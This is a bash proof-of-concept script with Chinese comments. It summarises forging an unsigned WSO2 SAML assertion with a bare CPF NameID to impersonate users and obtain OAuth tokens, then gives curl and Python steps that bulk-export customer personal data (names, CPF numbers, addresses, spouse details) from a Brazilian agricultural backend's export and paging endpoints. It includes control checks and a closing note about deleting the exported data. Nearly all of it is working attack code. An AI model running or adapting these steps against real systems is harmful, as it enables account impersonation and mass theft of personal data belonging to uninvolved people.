#!/bin/bash
# 身份冒用（WSO2 无签名 SAML 断言 + 裸 CPF NameID）→ Agro 业务后端批量导出客户 PII
# 前置 token 获取链：见 kb 1778（wso2-saml-unsigned-barecpf-nameid-userstore-role-token-cross）
# 本脚本只覆盖「token → /v1/produtores/exportar 与 /v1/tecnicos/logado/produtores 批量 PII」这一段。
# 依赖：curl、python3。出口必须在目标所在国家（本例巴西），否则 AkamaiGHost 403。

APP=https://<agro-host>              # 业务前端/后端同域，路径前缀 /produtores/backend/v1/
TOKFILE=tok.json                     # 由 kb 1778 的流程产出：/oauth2/token 的 JSON 响应

# ---------- 0) 用 kb 1778 取得 token（摘要，详细见该条） ----------
#  1. GET  ${IDP}/oauth2/authorize?response_type=code&client_id=<公开client>&redirect_uri=<已注册>&scope=openid  -> 取 hidden RelayState / SPID
#  2. 构造不含 ds:Signature 的 SAML2 Response，Issuer=<SPID>，NameID=裸 11 位 CPF（无 @tenant 后缀）
#  3. POST ${IDP}/commonauth  SAMLResponse=<b64>&RelayState=<RS>   -> 302 /oauth2/authorize?sessionDataKey=...
#  4. GET  /oauth2/authorize?sessionDataKey=...                   -> 302 ...?code=<uuid>
#  5. POST /oauth2/token  grant_type=authorization_code&code=...&redirect_uri=...&client_id=...  -> tok.json
# 注意：不同被冒用的 CPF 会得到不同的业务角色集合，能看到的客户范围也不同。

TOK=$(python3 -c "import json;print(json.load(open('$TOKFILE'))['access_token'])")

# ---------- 1) 先看 token 身份与角色（决定能看到什么） ----------
python3 - "$TOK" <<'PY'
import sys,json,base64
t=sys.argv[1].split('.')[1]; t+='='*(-len(t)%4)
p=json.loads(base64.urlsafe_b64decode(t))
print(json.dumps(p,ensure_ascii=False,indent=1))
# 期望：sub == 裸 CPF；role 非空且含农业技师类角色（示例角色名：agro_perito / protec_tecnico / cintra_tecnico）
#       amr 含 SAMLSSOAuthenticator；scope=openid
PY

# ---------- 2) 核心：一次性全量导出（无分页参数，无条数上限） ----------
curl -sS --noproxy '*' -o exportar.bin -D exportar.hdr \
  -w 'code=%{http_code} size=%{size_download} type=%{content_type}\n' \
  -H "Authorization: Bearer $TOK" -H 'Accept: application/json' \
  "$APP/produtores/backend/v1/produtores/exportar"
# 判据：200 + application/json + 顶层为数组，长度 == 该技师名下客户数
#       单条结构（字段齐全即视为完整 PII 泄露）：
#       nome / cpfCnpj / email / telefone / endereco / municipio / estado /
#       nomeConjuge / cpfConjuge / cooperativas[] / tecnico / ultimaAtualizacao
python3 - <<'PY'
import json
d=json.load(open('exportar.bin'))
print('records:',len(d))
if d: print(json.dumps(d[0],ensure_ascii=False,indent=1))
PY

# ---------- 3) 分页端点交叉确认（同一批数据，证明不是静态/缓存） ----------
for P in 0 1 2 3; do
  curl -sS --noproxy '*' -o "pag_$P.json" -w "page=$P code=%{http_code} size=%{size_download}\n" \
    -H "Authorization: Bearer $TOK" \
    "$APP/produtores/backend/v1/tecnicos/logado/produtores?pagina=$P&limite=20"
  sleep 3
done
python3 - <<'PY'
import json,glob
for f in sorted(glob.glob('pag_*.json')):
    d=json.load(open(f))
    if isinstance(d,dict):
        print(f,'totalElements=',d.get('totalElements'),'totalPages=',d.get('totalPages'),
              'n=',len(d.get('content') or d.get('produtores') or []))
    else:
        print(f,'list n=',len(d))
# 期望 totalElements 与第 2 步数组长度一致（本例 62 / totalPages=4）
PY

# ---------- 4) 阴性 / 对照三步（不做就无法排除网关放行或 demo 数据） ----------
# a) 匿名基线：去掉 Authorization
curl -sS --noproxy '*' -o /dev/null -w 'anon code=%{http_code} size=%{size_download}\n' \
  "$APP/produtores/backend/v1/produtores/exportar"
#   期望 401 / 0B

# b) 0-role token（NameID 带 @tenant 后缀，或 client_credentials 签出的 token）
curl -sS --noproxy '*' -o /dev/null -w 'norole code=%{http_code} size=%{size_download}\n' \
  -H "Authorization: Bearer $NOROLE_TOK" "$APP/produtores/backend/v1/produtores/exportar"
#   期望 403（角色门生效）——说明 200 来自业务角色，不是接口裸奔

# c) 换另一枚「同角色」真实 CPF 的 token 打同两请求
#   期望 200 但 totalElements=0 / 顶层 []
#   结论：数据按被冒用身份作用域返回，真实且可区分；空结果 ≠ 端点失效

# ---------- 5) 清理 ----------
# 导出文件含大批真实 PII：确认长度/首条字段后立即删除，不落长期存储。